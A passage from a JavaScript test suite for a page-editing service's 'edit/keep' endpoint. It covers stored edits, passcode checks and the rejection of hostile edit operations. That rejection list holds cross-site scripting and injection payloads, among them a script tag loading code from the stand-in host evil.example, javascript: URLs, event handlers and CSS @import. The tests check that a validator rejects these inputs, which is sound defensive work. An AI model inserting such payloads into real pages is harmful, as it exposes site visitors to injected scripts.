      const other = siteRow('p_other'); const ctx = seeded({}, { seed: { [SITE_KEY]: [other] } }); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero', css: 'ignored' } }));
      assert.deepEqual(edit(await stored(ctx)).proposal.reach, { level: 'block', block: 'ev-hero' }); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 2); assert.deepEqual(list[0], other);
      const { at, ...row } = list[1]; assert.ok(at); assert.deepEqual(row, { proposalId: 'pek3x9a2', threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: [STYLE, WORDS], note: 'Edited on the page: Title: letter spacing 2 px; Title: words', shown: true }); });
    test('kept again: one row, with the new ops', async () => { const ctx = seeded(); const reach = { level: 'style' }; await post(ctx, 'edit/keep', keepBody({ reach })); await post(ctx, 'edit/keep', keepBody({ reach, ops: [STYLE] })); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1); assert.deepEqual(list[0].ops, [STYLE]); assert.equal(list[0].level, 'style'); });
    test('kept again for this element only: the row goes', async () => { const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero' } })); await post(ctx, 'edit/keep', keepBody()); assert.deepEqual(await stored(ctx, SITE_KEY), []); assert.ok(!('reach' in edit(await stored(ctx)).proposal)); });
  });

  describe('hostile ops: 400, and the stored thread is unchanged', () => {
    const hostile = { 'a script': { op: 'script', js: 'alert(1)' }, 'an insert': { op: 'insert', parent: 'body', position: 'beforeend', html: '<p>x</p>' }, 'a move': { op: 'move', target: 'h1', parent: 'footer', position: 'beforeend' }, 'words with a script': { op: 'content', target: 'h1', html: 'x<script src=//evil.example/x.js></script>' }, 'words with a handler': { op: 'content', target: 'h1', html: '<b onclick="x()">x</b>' }, 'a javascript: link': { op: 'content', target: 'h1', html: '<a href="javascript:x()">x</a>' },
      'an href': { op: 'attr', target: 'a', set: { href: '/elsewhere' } }, 'a javascript: src': { op: 'attr', target: 'img', set: { src: ' javascript:alert(1)' } }, 'css with @import': { op: 'style', css: 'a{} @import "x.css";' }, 'css that closes the style': { op: 'style', css: 'a{}</style>' }, 'a selector with a rule': { op: 'attr', target: 'img{}', set: { alt: 'x' } } };
    for (const [name, op] of Object.entries(hostile)) {
      test(`${name}, on a new entry`, async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ ops: [STYLE, op], reach: { level: 'style' } })); assert.equal(r.status, 400); assert.ok(r.body.error); untouched(ctx, before); assert.equal(ctx.store.raw(SITE_KEY), null); });
      test(`${name}, on a kept entry`, async () => { const ctx = seeded(); await post(ctx, 'edit/keep', keepBody()); const before = ctx.store.raw(THREADS_KEY); ctx.store.puts.length = 0; const r = await post(ctx, 'edit/keep', keepBody({ ops: [op] })); assert.equal(r.status, 400); untouched(ctx, before); }); }
    test('more than 200 ops; an oversized change', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); assert.equal((await post(ctx, 'edit/keep', keepBody({ ops: Array(201).fill(STYLE) }))).status, 400); const big = { op: 'style', css: 'a'.repeat(110000) }; assert.equal((await post(ctx, 'edit/keep', keepBody({ ops: [big, big, big, big] }))).status, 400); untouched(ctx, before); });
  });

  describe('the passcode (env.SL_CODE)', () => {
    const env = { SL_CODE: 'demo-2026' };
    for (const code of [undefined, 'wrong', 'demo-2027', 'demo-20260']) test(`code ${JSON.stringify(code)}: 401, nothing written`, async () => { const ctx = seeded({}, { env }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ code })); assert.equal(r.status, 401); assert.equal(r.body.error, 'passcode'); untouched(ctx, before); });
    test('the right code passes', async () => { const ctx = seeded({}, { env }); const r = await post(ctx, 'edit/keep', keepBody({ code: 'demo-2026' })); assert.equal(r.status, 200); assert.ok(edit(await stored(ctx))); });
  });
});
